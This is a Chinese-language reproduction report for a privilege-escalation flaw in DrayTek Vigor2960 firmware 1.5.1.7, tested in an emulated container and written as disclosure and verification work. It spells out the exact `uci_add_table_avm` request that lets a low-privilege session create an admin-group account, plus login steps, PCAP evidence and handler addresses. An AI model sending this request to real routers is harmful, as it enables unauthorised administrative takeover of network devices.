# VULN-uciavm-appuser-escalation —— DrayTek Vigor2960 1.5.1.7 `uci_add_table_avm` 对 level-1 会话开放并可在 `admin` 组创建 appuser 账号（提权到 level 7，复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0`），本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=uci_add_table_avm`（handler vaddr 0x25f94）。会话门 0x26030 → `0x1e0d4`，`subs r1,r0,#0; ble`，即 **level > 0**（而同族 `add_table`/`set_table`/`set_table_detail`/`modifyrow`/`rename_table`/`delete_table` 都是 level > 3）
- 触发机理：handler 插入 UCI section、把表单选项（`pass`、`sysuser`、`state`、`group` 等）经 0x15664 `uci_set` 写入并调用 hook 0x17758 → `/bin/config_apply appuser` → `/etc/init.d/appuser apply`；当 `sysuser=true` 时执行 `adduser -h /tmp -G <group> -D <name> -s /usr/bin/clish`，`<group>` 直接取自请求参数。新账号落在所请求的系统组（gid 500 = admin），`action=login` 按主组名映射 UI 角色与会话等级（admin → 角色 `admin`、level 7）
- 可观察现象（对照 → 触发）：
  - 上下文：level-1 登录 `w5user` → 正文 `user`，`check_skip_login` → `1\nw5user`
  - 对照（无 Cookie）：同一 `uci_add_table_avm` 请求 → HTTP 200 `status: -10`
  - 触发：level-1 会话发 `uci_add_table_avm&config=appuser&table=w5ma&sectiontype=profile&pass=<测试口令>&sysuser=true&state=enable&group=admin` → HTTP 200 `status 0`；`/fw/etc/passwd` 新增 `w5ma:...:706:500:...`（gid 500 = admin）
  - 触发（登录）：`action=login` 用 `w5ma`/测试口令 → 正文 `admin`；`check_skip_login` → `7\nw5ma`（会话 level 7）
  - 上下文：level>6 的 `getSWMMsg` → 新会话返回 `status -1`（过了门），原 level-1 会话返回 `status 1`
- 证据（本目录）：
  - `evidence/VULN-uciavm-appuser-escalation.pcap` —— 155 帧真实 dumpcap 抓包（sha256 `9b7492f68f170f1ae426dcbd28268539ffccf557e20e05cc3bd61a65ba80fc86`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-uciavm-appuser-escalation.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`（耗时 11s，nonce `RV-fdac35f594a53846a77a54cb`）

## 2. 前置条件与边界

- 需要**已认证的 level-1（`user` 组）会话**（`uci_add_table_avm` 的门是 level > 0）
- 出厂快照没有低权限账号，实验由 PoC 通过 `docker exec` 幂等追加测试账号 `w5user`（uid 705，主组 `user`(502)，口令哈希固化在 PoC 内）到 `/fw/etc/persistence/data/passwd`；并重置每 IP 登录失败计数 `/fw/tmp/login_ip` 为 `{}`
- PoC 开始时清理上次运行的 `w5ma` 账号与 `appuser.w5ma` section（`docker exec` + `chroot /fw /sbin/uci delete/commit`），保证可重复运行
- 只测了 `group=admin`（level 7）；`group=operator`（level 4）未测
- 新账号的口令是 PoC 固定测试值（`W5Test#88`），仅用于本地仿真容器
- 只在 Docker + qemu-user 固件仿真验证，未上真机

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip` 内 `V2960_1517.all`；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7）；容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`；本次验证实例是容器 `vigor2960-rv5`（宿主 18125→容器 80）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-uciavm-appuser-escalation.py" --target http://127.0.0.1:18096 \
     --cve VULN-uciavm-appuser-escalation --project "$PROJ" \
     --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的容器是 `vigor2960-rv5`、宿主端口 18125（抓包 filter `tcp port 18125`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-uciavm-appuser-escalation.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头；容器名用 `--container` 或环境变量 `VIGOR_CONTAINER` 指定）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-uciavm-appuser-escalation.pcap`，155 帧，22956 字节，sha256 `9b7492f68f170f1ae426dcbd28268539ffccf557e20e05cc3bd61a65ba80fc86`
- 本次运行 nonce：`RV-fdac35f594a53846a77a54cb`（见 `MANIFEST.json`；PCAP 原始字节里可检索到 10 次，证明抓包来自本次 PoC 运行）
- 登记时间（`MANIFEST.json` 的 `verified_at`，finalize 回填）：`2026-12-22T04:13:40Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18125`，started_at=`2026-12-22T04:07:37Z`，stopped_at=`2026-12-22T04:07:48Z`，tag=`rv-VULN-uciavm-appuser-escalation-1797912457-2496028`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-fdac35f594a53846a77a54cb`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，共 10 个 POST / 10 个 200 响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 |
| 22 | `action=login`（w5user base64） | 26 | 200，`user` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=check_skip_login`（level-1） | 42 | 200，`1\nw5user` |
| 52 | `action=uci_add_table_avm&config=appuser&table=w5ma&sectiontype=profile&pass=<测试口令>&sysuser=true&state=enable&group=admin`，**无** Cookie（对照） | 58 | 200，`status -10` |
| 68 | 同请求，level-1 会话（触发） | 74 | 200，`status 0`；`/fw/etc/passwd` 新增 `w5ma`（gid 500） |
| 84 | `action=get_validation_code` | 90 | 200 |
| 98 | `action=login`（`w5ma`/测试口令 base64） | 104 | 200，`admin` + Cookie |
| 115 | `action=check_skip_login`（新会话） | 119 | 200，`7\nw5ma` |
| 127 | `action=getSWMMsg`（level>6），新会话（上下文） | 135 | 200，`status -1`（过了门） |
| 143 | `action=getSWMMsg`，原 level-1 会话（对照） | 151 | 200，`status 1` |

### 5.2 关键响应 / 日志

- 对照（无 Cookie）：HTTP 200 `{"response": {"status": -10,...}}`
- 触发（level-1 `uci_add_table_avm`）：HTTP 200 `{"response": {"status": 0,...}}`；`docker exec vigor2960-rv5 sh -c "grep '^w5ma:' /fw/etc/persistence/data/passwd"` → `w5ma:$1$...:706:500:Linux User,,,:/tmp:/usr/bin/clish`（gid 500 = admin）
- `chroot /fw /sbin/uci show appuser.w5ma` → `sysuser=true`、`state=enable`、`group=admin`、`pass=<测试口令>`
- 触发（登录）：`action=login` → 正文 `admin`；`check_skip_login` → `7\nw5ma`
- 上下文：`getSWMMsg` 新会话 `status -1`（门通过后 handler 自身报错），原 level-1 会话 `status 1`（被 level>6 门拒绝）
- PoC 每次请求都带 `X-Repro-Nonce: RV-fdac35f594a53846a77a54cb`，该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（w5user） | 返回 `user` + Cookie | 200 `user`，带 `SESSION_ID_VIGOR` |
| 上下文 | level-1 `check_skip_login` | `1\nw5user` | 200 `1\nw5user` |
| 对照 | `uci_add_table_avm` 无 Cookie | 门拒绝 | 200 `status -10` |
| 触发 | level-1 `uci_add_table_avm ... group=admin sysuser=true` | 创建 admin 组账号 | 200 `status 0`，`w5ma` 落盘 gid 500 |
| 触发 | `action=login` 用新账号 | 角色 `admin` | 200 正文 `admin`，`check_skip_login` → `7\nw5ma` |
| 上下文 | 新会话 vs level-1 会话 `getSWMMsg` | 新会话过门、旧会话被拒 | `status -1` vs `status 1` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`）验证，未上真机
- 只测了 `group=admin`；`group=operator` 及其它组未测
- 低权限账号为实验预置（出厂快照无 user 组账号），非默认可达
- 新账号的口令是固定测试值，仅用于本地仿真容器
- 未测创建账号后的持久化/重启行为（一次性容器验证后即删）
- 本报告引用的 hunt 阶段证据（无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt12/hunt/findings/VULN-uciavm-appuser-escalation.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `uci_add_table_avm` 0x25f94（门 0x26030 / `subs r1,r0,#0` 0x2603c）、`uci_insert_section` 0x260a0、`uci_set` 0x15664、`uci_save` 0x17ca0/0x17cbc、hook 0x17758；会话门 0x1e0d4；`/etc/apply_mapping` 的 appuser 项；`/etc/init.d/appuser`
- CWE-862: Missing Authorization；CWE-269: Improper Privilege Management
